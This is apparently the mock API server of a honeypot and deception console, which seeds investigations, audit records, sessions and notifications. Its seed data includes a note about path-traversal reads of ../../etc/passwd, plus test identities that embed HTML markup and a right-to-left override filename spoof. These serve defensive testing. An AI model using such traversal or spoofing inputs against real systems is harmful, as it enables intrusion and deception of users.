      const e = makeEvent(now - Math.floor(rand() ** 1.3 * FORWARD_SPAN));
      e.node = { id: n.id, name: n.name };
      events.push(e);
    }
  });
  if (local && t.fleet.evidenceNodes.length) {
    const twin = events.find((e) => !e.node && Date.parse(e.time) > now - FORWARD_SPAN);
    const copy = events.find((e) => e.node?.id === t.fleet.evidenceNodes[t.fleet.evidenceNodes.length - 1].id);
    if (twin && copy) copy.id = twin.id;
  }
  events.sort((a, b) => Date.parse(b.time) - Date.parse(a.time));
  // Scripted sessions keep milliseconds: their sub-second cadence is the point.
  events.forEach((e) => { if (!e._story) e.time = e.time.replace(/\.\d+Z$/, 'Z'); });
  // Events are found by id within an origin ("local" or a node id).
  t.byKey = new Map(events.map((e) => [keyOf(e.id, originOf(e)), e]));
  t.localById = (id) => t.byKey.get(keyOf(id, LOCAL));
  t.localEvents = () => events.filter((e) => !e.node);
  if (local) {
    const ago = (ms) => new Date(now - ms).toISOString().replace(/\.\d+Z$/, 'Z');
    const a = newInv(t, 'MCP tool abuse from 203.0.113.7', 'high', t.localEvents().filter((e) => e.source === '203.0.113.7').slice(0, 6).map((e) => e.id), 'ana', 'open', { at: ago(5 * 3600e3) });
    a.event_ids.push('f'.repeat(32)); // aged out of the index on purpose
    // One of each state: two kept, one altered, one the case had no room
    // for, the rest attached before copies existed.
    a.event_ids.slice(0, 2).forEach((x) => { a.kept[x] = { at: a.created_at }; });
    a.kept[a.event_ids[2]] = { at: a.created_at, altered: true };
    a.unkept[a.event_ids[3]] = 'case_limit';
    pushActivity(a, { at: ago(5 * 3600e3 - 60e3), actorId: 'cfg:ana', actorName: 'ana', kind: 'attach', detail: '7 events' });
    a.notes.push({ id: hex(8), time: ago(4 * 3600e3), author: 'ana', text: 'Read_file attempts against ../../etc/passwd, then a canary hit.\nNo outbound activity observed.' });
    pushActivity(a, { at: ago(4 * 3600e3), actorId: 'cfg:ana', actorName: 'ana', kind: 'note', detail: '' });
    pushActivity(a, { at: ago(3 * 3600e3), actorId: 'cfg:ada', actorName: 'ada', kind: 'priority', detail: 'medium → high' });
    a.assignee = 'cfg:ana';
    pushActivity(a, { at: ago(50 * 60e3), actorId: 'cfg:ada', actorName: 'ada', kind: 'assignee', detail: 'unassigned → ana' });
    a.updated_at = ago(50 * 60e3);
    const b = newInv(t, 'Scanner noise baseline', 'low', t.localEvents().slice(100, 103).map((e) => e.id), 'ada', 'monitoring', { at: ago(30 * 3600e3) });
    b.assignee = 'cfg:ada';
    for (const x of b.event_ids) b.kept[x] = { at: b.created_at };
    pushActivity(b, { at: ago(29 * 3600e3), actorId: 'cfg:ada', actorName: 'ada', kind: 'status', detail: 'open → monitoring' });
    newInv(t, 'Closed: SSH credential spray', 'medium', [], 'ana', 'closed', { at: ago(3 * 86400e3) });
    // Large scale: a team's worth of cases, some assigned, some not.
    if (LARGE_SCALE) {
      const people = [null, 'cfg:ana', 'cfg:ada', 'acc_7k2m9q4wz1', null];
      const statuses = ['open', 'open', 'monitoring', 'closed'];
      const local = t.localEvents();
      for (let i = 0; i < 80; i++) {
        const src = local[(i * 613) % local.length].source;
        const ids = local.filter((e) => e.source === src).slice(0, 1 + (i % 40)).map((e) => e.id);
        const inv = newInv(t, `${pick(['Replay of planted key', 'Tool abuse', 'Credential spray', 'Scanner sweep', 'Agent canary'])} from ${src}`, pick(['low', 'medium', 'high']), ids, pick(['ana', 'ada']), statuses[i % 4], { at: ago((i + 1) * 5.5 * 3600e3) });
        inv.assignee = people[i % people.length];
        if (inv.assignee) pushActivity(inv, { at: ago((i + 1) * 5.5 * 3600e3 - 600e3), actorId: 'cfg:ada', actorName: 'ada', kind: 'assignee', detail: 'unassigned → assigned' });
      }
    }
    // Large scale: a month of audit history before anyone signs in.
    if (LARGE_SCALE) for (const r of auditBackfill({ now, rand })) record(t, r.actor, r.role, r.action, r.target, r.outcome, r.remote, r.detail, {}, r.time);
  } else {
    // Investigations annotate local observations only; this tenant has none,
    // so its cases hold notes but no attached evidence.
    const a = newInv(t, `Lisbon edge sweep (${name})`, 'medium', [], 'ana');
    a.notes.push({ id: hex(8), time: a.created_at, author: 'ana', text: `Forwarded copies only in tenant ${name}; each node's own store is authoritative.` });
  }
  return t;
}

// `by` is the creator's name; `byId` its principal id (configured
// operators are cfg:<name>). Round 8 fields are kept on every record and
// stripped from responses when --round8 off.
function newInv(t, title, priority, eventIds, by, status = 'open', { byId = `cfg:${by}`, origin = null, assignee = null, at = stamp() } = {}) {
  const id = `inv_${hex(12)}`;
  const inv = { id, archived_at: null, archived_by: null, kept: {}, unkept: {}, title, status, priority, created_at: at, updated_at: at, created_by: by, event_ids: [...eventIds], notes: [], origin, assignee, activity: [] };
  pushActivity(inv, { at, actorId: byId, actorName: by, kind: 'created', detail: origin ? `from ${origin.kind} ${origin.id}` : '' });
  t.investigations.set(id, inv);
  return inv;
}

// Audit records chain per tenant. OIDC records add `issuer` and `subject`
// (both external claims); other records omit them.
function record(t, actor, role, action, target, outcome, remote, detail = '', extra = {}, time = stamp()) {
  const rec = { seq: t.audit.length + 1, time, actor, role, action, target, outcome, remote, detail, ...extra, prev_hash: t.prevHash };
  rec.hash = createHash('sha256').update(JSON.stringify(rec)).digest('hex');
  t.prevHash = rec.hash;
  t.audit.push(rec);
}

const FORWARD_SPAN = 20 * 3600e3;
const tenants = new Map(TENANTS.map((name, i) => [name, buildTenant(name, i === 0)]));
const localTenant = tenants.get(LOCAL_TENANT);

const summaryOf = (e) => {
  const { _integrity, _cites, _story, _tokens, _client, ...pub } = e;
  return pub;
};

// ---- Principals, sessions -------------------------------------------------------

// Membership: admin and analyst belong to every tenant (in declared order);
// the viewer only to the local tenant, so one principal sees tenant UI
// without a switcher.
const ALL = [...TENANTS];
const TOKENS = new Map([
  ['dev-viewer', { name: 'vera', role: 'viewer', tenants: [LOCAL_TENANT] }],
  ['dev-analyst', { name: 'ana', role: 'analyst', tenants: ALL }],
  ['dev-admin', { name: 'ada', role: 'admin', tenants: ALL }],
]);
// Synthetic identities at the fake provider. Subjects are external claims
// and deliberately awkward (markup, a right-to-left override) to exercise
// evidence rendering in the audit trail. "nobody" has no operator mapping.
const oidcIssuer = () => `http://${HOST}:${PORT}/__mock/idp`;
const OIDC_DISPLAY_NAME = 'Example IdP (mock)';
const IDENTITIES = new Map([
  ['ada', { sub: '00u1ada-synthetic-7f3c', name: 'ada@example.test', role: 'admin', tenants: [...ALL].reverse() }],
  ['ana', { sub: 'auth0|ana‮txt.exe', name: 'ana@example.test', role: 'analyst', tenants: ALL }],
  ['vera', { sub: '<b>vera</b>@example.test', name: 'vera@example.test', role: 'viewer', tenants: [LOCAL_TENANT] }],
  ['nobody', { sub: 'unmapped-synthetic-0000', name: '', role: '', tenants: [] }],
]);

const sessions = new Map(); // sid → { name, role, auth_method, tenant, tenants, csrf_token, expires_at, account_id, created_at, last_seen_at, remote, client }
const accounts = createAccounts({ tenants: TENANTS, localTenant: LOCAL_TENANT, configured: TOKENS, tokenLogin: TOKEN_AUTH, round6: ROUND6, round13: ROUND13, settingsEditing: SETTINGS_EDITING });
// --posture-acceptable off answers like a round-6 server without the r7
// `acceptable` / `acceptable_reason` fields on posture checks.
const argAcceptable = process.argv.indexOf('--posture-acceptable');
const ACCEPTABLE_FIELD = (argAcceptable > 0 ? process.argv[argAcceptable + 1] : 'on') !== 'off';
const acceptance = createAcceptance({ round6: ROUND6, acceptableField: ACCEPTABLE_FIELD });

// The posture review of a tenant; with round 6, a check derived from the
// console settings overlay and accepted risk.
function postureBody(T, events, { raw = false, caller } = {}) {
  const sensorsList = T.local ? [...SENSORS, ...AI_SENSORS] : [];
  const tokens = T.local ? tokenCatalog(decoyCatalog(sensorsList)) : [];
  const body = postureOf({ sensors: sensorsList, honeytokens: tokens, rules: CATALOG_RULES.length, index: snapshot(events).bounds.index, principals: TOKENS.size, oidc: OIDC_AUTH });
  if (!ROUND6) return body;
  const ttl = accounts.overlay.sessionTtl();
  const long = ttl > 28800;
  body.checks.push({
    id: 'POS-015', area: 'access', status: long ? 'attention' : 'ok',
    title: long ? `Console sessions last ${Math.round(ttl / 3600)} hours` : 'Console sessions end within 8 hours',
    detail: `console.session_ttl_seconds is ${ttl}${long ? ', longer than the 8 hours the hardening guide suggests. A stolen session cookie stays useful that long.' : '.'}`,
    recommendation: long ? 'Keep sessions at 8 hours or less, or revert the console override in Settings, Security and access.' : '',
    doc: 'docs/configuration.md#console',
  });
  body.summary = { attention: 0, ok: 0, info: 0 };
  for (const c of body.checks) body.summary[c.status]++;
  return raw ? body : acceptance.decorate(body, caller);
}

// Round 8: each tenant's notification inbox, seeded from what its index
// and console state already hold.
for (const T of tenants.values()) {
  T.notify = createNotifications({ rand });
  if (!ROUND8) continue;
  const sn = snapshot(T.events, T.local ? 'complete' : 'unavailable');
  seedNotifications(T.notify, {
    events: [...T.events].reverse(),
    campaigns: ROUND4 ? campaignsOf(sessionsOf(T.name, sn.events)).map(publicCampaign) : [],
    posture: T.local ? postureBody(T, T.events, { raw: true }) : null,
    recovery: ROUND13,
    investigations: [...T.investigations.values()],
    ruleTitle: (id) => RULE_BY_ID.get(id)?.title || '',
    now,
    folded: ROUND12 ? [foldedNotice('AGT-001', 'agent_canary', 'high', T.events), foldedNotice('HT-001', 'honeytoken_replay', 'critical', T.events)].filter(Boolean) : [],
    seen: ROUND12 ? (e) => visitorOf(memoryOf(T), e.source, e.time).seen : null,
    principals: T.local ? { admin: 'cfg:ada', analyst: 'cfg:ana', viewer: 'cfg:vera' } : { analyst: 'cfg:ana' },
  });
}

const sessionView = (s) => ({
  principal: { name: s.name, role: s.role, auth_method: s.auth_method, tenant: s.tenant, tenants: s.tenants },
  tenant: s.tenant, tenants: s.tenants, csrf_token: s.csrf_token, expires_at: s.expires_at,
});

function newSession(fields) {
  const sid = randomBytes(24).toString('base64url');
  const s = { csrf_token: randomBytes(24).toString('base64url'), expires_at: new Date(Date.now() + SESSION_TTL * 1000).toISOString().replace(/\.\d+Z$/, 'Z'), created_at: stamp(), ...fields };
  sessions.set(sid, s);
  return { sid, s };
}

const sessionCookie = (sid) => `aegismesh_session=${sid}; HttpOnly; SameSite=Strict; Path=/; Max-Age=${SESSION_TTL}`;

// Display name of a principal id (configured, managed or single sign-on).
const principalName = (id) => (id ? accounts.accounts.get(id)?.name || (id.startsWith('cfg:') ? id.slice(4) : id) : null);

// The visit a case is about, and what to do about it (round 12).
const sessionAt = (t) => (source, evs) => sessionsOf(t.name, t.events).find((x) => x.source === source && x._events.some((e) => e.id === evs[0]?.id));
const guidanceOf = (id) => { const r = CATALOG_RULES.find((x) => x.id === id); return r?.guidance || ''; };

const invView = (t, inv, detail) => {
  const { activity, origin, assignee, kept, unkept, archived_at, archived_by, ...out } = inv;
  const indexed = inv.event_ids.map(t.localById).filter(Boolean);
  if (detail) {
    out.events = indexed.map(summaryOf).sort((a, b) => Date.parse(b.time) - Date.parse(a.time));
  } else {
    delete out.notes;
  }
  if (ROUND8) {
    Object.assign(out, { origin: origin || null, assignee: assignee || null, assignee_name: principalName(assignee), event_count: inv.event_ids.length, max_severity: invSummaryOf(indexed).max_severity });
    if (detail) Object.assign(out, { activity: activity.map((a) => ({ ...a })), summary: invSummaryOf(indexed, inv.event_ids) });
  }
  if (ROUND11) {
    const evidence = evidenceOf(inv, (id) => Boolean(t.localById(id)));
    const counts = evidenceCounts(evidence);
    Object.assign(out, { archived_at, archived_by });
    if (detail) { out.evidence = evidence; Object.assign(out.summary, counts); }
    if (detail && ROUND12) Object.assign(out, { visit: caseVisit({ inv, events: indexed, memory: memoryOf(t), sessionAt: sessionAt(t), actor: actorOf }), next_steps: nextStepsOf(out.summary.rule_ids, guidanceOf) });
    if (ROUND13) Object.assign(detail ? out.summary : out, tallyOf(indexed));
    if (detail && ROUND13 && out.visit) { const seen = sessionAt(t)(out.visit.source, indexed); if (seen) Object.assign(out.visit, tallyOf(seen._events), { reading: { ...out.visit.reading, mixed: clientChanges(seen) > 0 } }); }
    if (!detail) Object.assign(out, { kept_events: counts.kept_events, indexed_only_events: counts.indexed_only_events, gone_events: counts.gone_events });
  }
  return out;
};

// ---- HTTP helpers ----------------------------------------------------------

function securityHeaders(extra = {}) {
  return {
    'X-Content-Type-Options': 'nosniff', 'Referrer-Policy': 'no-referrer', 'X-Frame-Options': 'DENY',
    'Content-Security-Policy': CSP, ...extra,
  };
}

function send(res, status, body, headers = {}) {
  if (status === 204) {
    res.writeHead(204, securityHeaders({ 'Cache-Control': 'no-store', ...headers }));
    return res.end();
  }
  res.writeHead(status, securityHeaders({ 'Content-Type': 'application/json', 'Cache-Control': 'no-store', ...headers }));
  const said = ROUND12 && status < 400 ? withLocality(body) : body;
  res.end(JSON.stringify(WORST && status < 400 ? worstCase(said) : said));
}

const ERR_STATUS = { invalid_argument: 400, unauthenticated: 401, forbidden: 403, not_found: 404, conflict: 409, rate_limited: 429, unavailable: 503, internal: 500 };
// A refusal with a reason of its own ("last_copy", "archived").
const refuse = (res, status, code, message) => send(res, status, { error: { code, message } });
const fail = (res, code, message, headers, status) => send(res, status || ERR_STATUS[code], { error: { code, message } }, headers);

function readBody(req, allowed) {
  return new Promise((resolve, reject) => {
    let size = 0;
    const chunks = [];
    req.on('data', (c) => {
      size += c.length;
      if (size > 64 * 1024) { reject(new Error('body exceeds 64 KiB')); req.destroy(); }
      chunks.push(c);
    });
    req.on('end', () => {
      if (!chunks.length) return resolve({});
      try {
        const v = JSON.parse(Buffer.concat(chunks).toString('utf8'));
        if (!v || typeof v !== 'object' || Array.isArray(v)) return reject(new Error('body must be a JSON object'));
        for (const k of Object.keys(v)) if (!allowed.includes(k)) return reject(new Error(`unknown field "${k}"`));
        resolve(v);
      } catch {
        reject(new Error('malformed JSON'));
      }
    });
  });
}

function cookieSession(req) {
  const m = /(?:^|;\s*)aegismesh_session=([A-Za-z0-9_-]+)/.exec(req.headers.cookie || '');
  const s = m && sessions.get(m[1]);
  if (!s) return null;
  if (Date.parse(s.expires_at) < Date.now()) { sessions.delete(m[1]); return null; }
  return { id: m[1], ...s };
}


function paginate(list, url, max = 200) {
  const limitRaw = url.searchParams.get('limit');
  const limit = limitRaw === null ? 50 : Number(limitRaw);
  if (!Number.isInteger(limit) || limit < 1 || limit > max) return { error: `limit must be 1..${max}` };
  const cursor = Number(url.searchParams.get('cursor') || 0);
  if (!Number.isInteger(cursor) || cursor < 0) return { error: 'invalid cursor' };
  const page = list.slice(cursor, cursor + limit);
  const next = cursor + limit < list.length ? String(cursor + limit) : '';
  return { page, next };
}

const WINDOW_MS = { '1h': 3600e3, '24h': 86400e3, '7d': 7 * 86400e3 };
const BUCKETS = { '1h': 60, '24h': 48, '7d': 56 };
const CLASSES = ['interaction', 'canary_invocation', 'correlation_signal'];
const SEV = ['info', 'low', 'medium', 'high', 'critical'];

function windowParam(url, res) {
  const w = url.searchParams.get('window') || '24h';
  if (!WINDOW_MS[w]) { fail(res, 'invalid_argument', 'window must be 1h, 24h or 7d'); return null; }
  return w;
}

function sourceSummaries(list) {
  const map = new Map();
  for (const e of list) {
    if (!e.source) continue;
    const s = map.get(e.source) || { source: e.source, events: 0, first_seen: e.time, last_seen: e.time, sensors: new Set(), kinds: new Set(), canary_invocations: 0, signals: 0, max_severity: '' };
    s.events++;
    if (e.time < s.first_seen) s.first_seen = e.time;
    if (e.time > s.last_seen) s.last_seen = e.time;
    s.sensors.add(e.sensor.id);
    if (e.sensor.kind) s.kinds.add(e.sensor.kind);
    if (e.classification === 'canary_invocation') s.canary_invocations++;
    if (e.classification === 'correlation_signal') s.signals++;
    if (SEV.indexOf(e.severity) > SEV.indexOf(s.max_severity)) s.max_severity = e.severity;
    map.set(e.source, s);
  }
  return [...map.values()].map((s) => ({ ...s, sensors: [...s.sensors], kinds: [...s.kinds] })).sort((a, b) => b.events - a.events);
}

// What a window's figures cover. The mock's index is complete unless
// `--readable short`; a hub that accepts forwarded copies cannot tell.
// `sn`: the figures read the newest events of that snapshot only.
const coverOf = (t, since, until, sn = null) => (sn?.bounds.scan_truncated
  ? coverage({ since, until, events: sn.events, cut: true, limit: 'analysis_sample' })
  : coverage({ since, until, events: t.events, cut: SHORT, limit: 'index_byte_budget', history: t.fleet.accepting && !SHORT ? 'unavailable' : 'complete' }));
const visitorsIn = (list) => list.filter((e) => e.classification !== 'correlation_signal').length;

function memoryOf(t) {
  const key = `${t.events.length}|${t.events[0]?.id}`;
  const held = memories.get(t);
  // With many events a live arrival may wait: building this again takes seconds.
  if (held && (held.key === key || (t.events.length > 5000 && Date.now() - held.at < 20e3))) return held.memory;
  const visits = sessionsOf(t.name, t.events);
  const camp = new Map();
  for (const c of campaignsOf(visits)) for (const m of c._members) camp.set(m.session.id, c.id);
  const memory = remember({ sessions: visits.map((x) => ({ ...publicSession(x), campaign_id: camp.get(x.id) ?? null, actor: actorOf(x) })), state: MEMORY });
  memories.set(t, { key, memory, at: Date.now() });
  return memory;
}
// Everybody who came in a window, also those whose events are gone.
const visitorsOf = (t, since, until) => windowVisitors({ memory: memoryOf(t), since, until, list: sourceSummaries(t.events.filter((e) => Date.parse(e.time) > since && Date.parse(e.time) <= until)) });

function overview(t, w) {
  const end = Date.now();
  const span = WINDOW_MS[w];
  const events = t.events;
  const inWin = events.filter((e) => Date.parse(e.time) > end - span);
  const prev = events.filter((e) => Date.parse(e.time) > end - 2 * span && Date.parse(e.time) <= end - span);
  const totals = (list) => ({
    events: list.length,
    ...Object.fromEntries(CLASSES.map((c) => [c, list.filter((e) => e.classification === c).length])),
    sources: new Set(list.map((e) => e.source).filter(Boolean)).size,
    sensors_active: new Set(list.map((e) => e.sensor.id)).size,
  });
  const n = BUCKETS[w];
  const size = span / n;
  const start0 = end - span;
  const emptyBuckets = () => Array.from({ length: n }, (_, i) => ({ start: new Date(start0 + i * size).toISOString().replace(/\.\d+Z$/, 'Z'), interaction: 0, canary_invocation: 0, correlation_signal: 0 }));
  const indexOf = (e) => Math.min(n - 1, Math.floor((Date.parse(e.time) - start0) / size));
  const buckets = emptyBuckets();
  for (const e of inWin) {
    const i = indexOf(e);
    if (i >= 0) buckets[i][e.classification]++;
  }
  // by_sensor: at most 64 sensor ids, the first ones met in newest-first
  // evidence; each with buckets on exactly the main series' starts (zeros
  // included). Grouped by sensor id across origins.
  const bySensor = new Map();
  for (const e of inWin) {
    let s = bySensor.get(e.sensor.id);
    if (!s) {
      if (bySensor.size >= 64) continue;
      s = { sensor_id: e.sensor.id, kind: e.sensor.kind, events: 0, buckets: emptyBuckets() };
      bySensor.set(e.sensor.id, s);
    }
    s.events++;
    const i = indexOf(e);
    if (i >= 0) s.buckets[i][e.classification]++;
  }
  const bySev = Object.fromEntries([...SEV, 'none'].map((x) => [x, 0]));
  for (const e of inWin) bySev[e.severity || 'none']++;
  const ruleCounts = new Map();
  for (const e of inWin) for (const r of e.rule_ids) ruleCounts.set(r, (ruleCounts.get(r) || 0) + 1);
  // Title and severity come from the rule's own catalog entry ('' for
  // correlations), not from another finding on the same event.
  return {
    window: w, generated_at: new Date(end).toISOString().replace(/\.\d+Z$/, 'Z'),
    totals: totals(inWin), previous_totals: totals(prev), buckets,
    by_sensor: [...bySensor.values()].sort((a, b) => b.events - a.events),
    by_severity: bySev,
    top_rules: [...ruleCounts].map(([rule_id, n2]) => ({ rule_id, title: RULE_BY_ID.get(rule_id)?.title || '', events: n2, severity: RULE_BY_ID.get(rule_id)?.severity || '' })).sort((a, b) => b.events - a.events || (a.rule_id < b.rule_id ? -1 : 1)),
    top_sources: sourceSummaries(inWin).slice(0, 10),
    recent_signals: inWin.filter((e) => e.classification === 'correlation_signal').slice(0, 10).map(summaryOf),
    open_investigations: [...t.investigations.values()].filter((i) => i.status === 'open').length,
    index: indexStats(t),
    ...(ROUND13 ? { signals_by_severity: severitiesOf(inWin) } : {}),
    ...(ROUND11 ? {
      visitor_events: visitorsIn(inWin), tool_signals: inWin.length - visitorsIn(inWin), previous_visitor_events: visitorsIn(prev),
      window_coverage: coverOf(t, end - span, end), previous_window_coverage: coverOf(t, end - 2 * span, end - span),
    } : {}),
    ...(t.fleet.accepting ? { by_node: byNode(inWin) } : {}),
    ...(ROUND12 ? { sources_seen: splitSeen(memoryOf(t), new Set(inWin.map((e) => e.source).filter(Boolean)), start0), visitor_memory: memoryOf(t).status, visitors: visitorsOf(t, start0, end) } : {}),
  };
}

// Accepting hubs only: events per origin in the window, sorted by id, with
// "local" (name "") for this node's own observations.
// Index occupancy: events == 0 means the index is empty (first run); a
// nonzero index with zero window totals is a quiet window.
function indexStats(t) {
  const ev = t.events;
  return { events: ev.length, capacity: 50000, oldest: ev.length ? ev[ev.length - 1].time : '', history: SHORT ? 'truncated' : t.fleet.accepting ? 'unavailable' : 'complete' };
}

function byNode(list) {
  const map = new Map();
  for (const e of list) {
    const id = originOf(e);
    const row = map.get(id) || { id, name: id === LOCAL ? '' : e.node.name, events: 0 };
    row.events++;
    map.set(id, row);
  }
  return [...map.values()].sort((a, b) => a.id.localeCompare(b.id));
}

function envelope(e) {
  return {
    schema: 'aegismesh.event/v1', id: e.id, time: e.time, seq: e.seq,
    sensor: e.sensor, classification: e.classification,
    observation: { remote: e.source, summary: e.summary, payload_preview: `${e.summary}\r\nUser-Agent: Mozilla/5.0 (synthetic)\r\n`, ...(ROUND13 ? sentFields(e) : {}) },
    detection: e.rule_ids.length ? { action: e.action, findings: e.rule_ids.map((r) => ({ rule_id: r, severity: e.severity })) } : null,
    payload_sha256: createHash('sha256').update(e.id).digest('hex'),
  };
}

// ---- SSE -------------------------------------------------------------------

// streams: Map of response → { tenant, sid, node } (node '' = all origins).
// A stream belongs to one session in one tenant; a tenant switch or a
// sign-out ends it, like the server.
const streams = new Map();
function emitLive(t) {
  // The local tenant observes locally and (on an accepting hub) receives
  // forwarded copies; another tenant only receives forwarded copies.
  const nodes = t.fleet.evidenceNodes;
  if (!t.local && !nodes.length) return;
  const e = makeEvent(Date.now());
  e.time = stamp();
  if (nodes.length && (!t.local || rand() < 0.35)) {
    const n = pick(nodes);
    e.node = { id: n.id, name: n.name };
  }
  t.events.unshift(e);
  t.byKey.set(keyOf(e.id, originOf(e)), e);
  for (const [res, st] of streams) {
    if (st.tenant !== t.name) continue;
    if (st.node && originOf(e) !== st.node) continue;
    res.write(`event: observation\ndata: ${JSON.stringify(summaryOf(e))}\n\n`);
  }
  // A live finding of severity high or critical becomes a notification
  // (grouped by rule and source within 10 minutes).
  if (!e.node) {
    const n = observationNotice(e, RULE_BY_ID.get(e.rule_ids[0])?.title || '');
    if (n) notify(t, { ...n, link: { route: 'event', id: e.id } });
  }
}
setInterval(() => { for (const t of tenants.values()) emitLive(t); }, 4000).unref();

function endStreams(sid) {
  for (const map of [streams, notifyStreams]) {
    for (const [res, st] of map) {
      if (st.sid !== sid) continue;
      map.delete(res);
      res.end();
    }
  }
}

// ---- Round 8: notifications ------------------------------------------------------

// Principals an investigation can be assigned to: enabled, a member of the
// tenant, with a role that includes investigations.read.
function assignees(T) {
  return [...accounts.accounts.values()]
    .filter((a) => a.status !== 'disabled' && a.tenants.includes(T.name) && accounts.permissionsOf({ account_id: a.id, role: a.role }).includes('investigations.read'))
    .map((a) => ({ id: a.id, name: a.name, kind: a.kind }))
    .sort((a, b) => a.name.localeCompare(b.name));
}

// notifyStreams: response → { tenant, sid, who, perms }.
const notifyStreams = new Map();
const sse = (res, event, data) => res.write(`event: ${event}\ndata: ${JSON.stringify(data)}\n\n`);
function notify(T, n) {
  if (!ROUND8) return null;
  const { item, grouped } = T.notify.add(n);
  for (const [res, st] of notifyStreams) {
    if (st.tenant !== T.name || !T.notify.visible(item, st.who, st.perms) || !T.notify.wanted(item, st.who)) continue;
    const v = T.notify.view(item, st.who);
    sse(res, 'notification', { id: v.id, kind: v.kind, severity: v.severity, title: v.title, summary: v.summary, link: v.link, created_at: v.created_at, updated_at: v.updated_at, group_count: v.group_count });
    sse(res, 'unread', { unread: T.notify.unreadCount(st.who, st.perms) });
  }
  return item;
}
function pushUnread(T, sid, who, perms) {
  for (const [res, st] of notifyStreams) if (st.tenant === T.name && st.who === who) sse(res, 'unread', { unread: T.notify.unreadCount(who, perms) });
}

// Burst: GET /__mock/burst?n=200 pushes n observations to every open stream
// in one tight loop, to measure how the UI copes with a live spike. It is a
// mock-only route (the product server has nothing like it). With --burst N
// the mock also fires one burst of N, 3s after each stream connects.
const argBurst = process.argv.indexOf('--burst');
const AUTO_BURST = argBurst > 0 ? Math.min(1000, Math.max(1, Number(process.argv[argBurst + 1]) || 200)) : 0;
function burst(n) {
  const count = Math.min(1000, Math.max(1, Math.floor(Number(n) || 0)));
  for (let i = 0; i < count; i++) for (const t of tenants.values()) emitLive(t);
  return count;
}
setInterval(() => {
  for (const res of [...streams.keys(), ...notifyStreams.keys()]) res.write(`event: heartbeat\ndata: {"time":"${new Date().toISOString()}"}\n\n`);
}, 15000).unref();

// ---- Router ----------------------------------------------------------------

async function api(req, res, url) {
  const p = url.pathname.slice('/api/v1'.length);
  const remote = req.socket.remoteAddress || '';
  const m = req.method;

  if (m === 'GET' && p === '/meta') {
    return send(res, 200, {
      product: 'AegisMesh', api_version: 'v1', version: '0.3.0-dev (mock)',
      auth: { token: TOKEN_AUTH, oidc: { enabled: OIDC_AUTH, display_name: OIDC_DISPLAY_NAME } },
      ...(ROUND6 ? accounts.overlay.meta() : {}),
    });
  }

  if (p.startsWith('/auth/oidc/')) return oidcRoute(req, res, url, p, m, remote);

  if (m === 'POST' && p === '/session') {
    let body;
    try { body = await readBody(req, ['token']); } catch (err) { return fail(res, 'invalid_argument', err.message); }
    if (!TOKEN_AUTH) return fail(res, 'unauthenticated', 'token sign-in is disabled');
    const principal = TOKENS.get(body.token) || (ROUND5 ? accounts.principalForKey(body.token) : null);
    if (!principal) {
      // No tenant resolved: multi-tenant servers keep this in a chain the
      // console API cannot read; single-tenant servers in the only chain.
      const why = ROUND13 && ROUND5 ? accounts.whyRefused(body.token) : { target: '', detail: '' };
      if (TENANTS.length === 1) record(localTenant, '', '', 'session.login_failed', why.target, 'denied', remote, why.detail);
      return fail(res, 'unauthenticated', 'invalid token');
    }
    // Token sign-in starts in the first configured membership.
    const { sid, s: sess } = newSession({
      name: principal.name, role: principal.role, auth_method: 'token', tenant: principal.tenants[0], tenants: [...principal.tenants],
      account_id: principal.account_id || accounts.configuredId(principal.name), key_expires_at: ROUND12 ? principal.key_expires_at || '' : undefined, remote, client: clientFamily(req.headers['user-agent']),
    });
    const old = cookieSession(req);
    if (old) { sessions.delete(old.id); endStreams(old.id); }
    record(tenants.get(sess.tenant), principal.name, principal.role, 'session.login', '', 'ok', remote);
    return send(res, 200, sessionView(sess), { 'Set-Cookie': sessionCookie(sid) });
  }

  const s = cookieSession(req);
  if (!s) return fail(res, 'unauthenticated', 'sign in required');
  // What the sessions list shows: last activity and address. The client
  // family is fixed at sign-in.
  Object.assign(sessions.get(s.id), { last_seen_at: stamp(), remote });
  const who = { name: s.name, role: s.role };
  const T = tenants.get(s.tenant);
  const events = T.events;
  if (m !== 'GET') {
    if (req.headers['x-aegismesh-csrf'] !== s.csrf_token) return fail(res, 'forbidden', 'missing or invalid CSRF header');
    if (req.headers.origin && req.headers.origin !== `http://${req.headers.host}`) return fail(res, 'forbidden', 'origin mismatch');
  }
  const audit = (...args) => record(T, ...args);
  // Permission checks (contract r6). The principal's permissions come from
  // its account's current role, so a role change applies on the next
  // request; an older server's session falls back to its built-in role.
  const perms = ROUND5 ? accounts.permissionsOf(s) : [...(BUILTIN[s.role] || [])];
  // Streams: 8 of one person, 16 in all. The refusal says which it was.
  const tooMany = (map, what) => {
    const mine = [...map.values()].filter((x) => x.by === s.account_id).length;
    if (mine < 8 && map.size < 16) return false;
    fail(res, 'too_many_requests', mine >= 8 ? `you already have 8 ${what} streams in progress; try again when one has finished` : `this tenant already has 16 ${what} streams in progress; try again when one has finished`, { 'Retry-After': '30' }, 429);
    return true;
  };
  const need = (perm, action, target = '') => {
    if (perms.includes(perm)) return true;
    audit(who.name, who.role, 'authz.denied', target, 'denied', remote, action);
    fail(res, 'forbidden', `requires ${perm}`);
    return false;
  };

  // ---- Round 8: in-console notifications (mock-notify.mjs) -----------------
  // Authentication is enough: items addressed to the principal need nothing
  // more; everything else is filtered by evidence.read in the store.
  if (ROUND8 && (p === '/notifications' || p.startsWith('/notifications/') || p === '/me/notification-preferences')) {
    const me = s.account_id;
    const N = T.notify;
    if (p === '/notifications' && m === 'GET') {
      for (const k of url.searchParams.keys()) if (!['unread', 'cursor', 'limit', 'kind', 'severity'].includes(k)) return fail(res, 'invalid_argument', `unknown parameter "${k}"`);
      const kind = url.searchParams.get('kind') || '';
      const severity = url.searchParams.get('severity') || '';
      if (kind && !NOTIFY_KINDS.includes(kind)) return fail(res, 'invalid_argument', 'unknown kind');
      if (severity && !NOTIFY_SEVERITIES.includes(severity)) return fail(res, 'invalid_argument', 'unknown severity');
      const unread = url.searchParams.get('unread');
      if (unread !== null && unread !== '1' && unread !== '0') return fail(res, 'invalid_argument', 'unread must be 1 or 0');
      const limit = Number(url.searchParams.get('limit') || 50);
      if (!Number.isInteger(limit) || limit < 1 || limit > 200) return fail(res, 'invalid_argument', 'limit must be 1..200');
      const cursor = Number(url.searchParams.get('cursor') || 0);
      if (!Number.isInteger(cursor) || cursor < 0) return fail(res, 'invalid_argument', 'invalid cursor');
      return send(res, 200, N.list(me, perms, { unread: unread === '1', cursor, limit, kind, severity }));
    }
    if (p === '/notifications/read' && m === 'POST') {
      let b;
      try { b = await readBody(req, ['ids', 'all', 'before']); } catch (err) { return fail(res, 'invalid_argument', err.message); }
      const byIds = Array.isArray(b.ids);
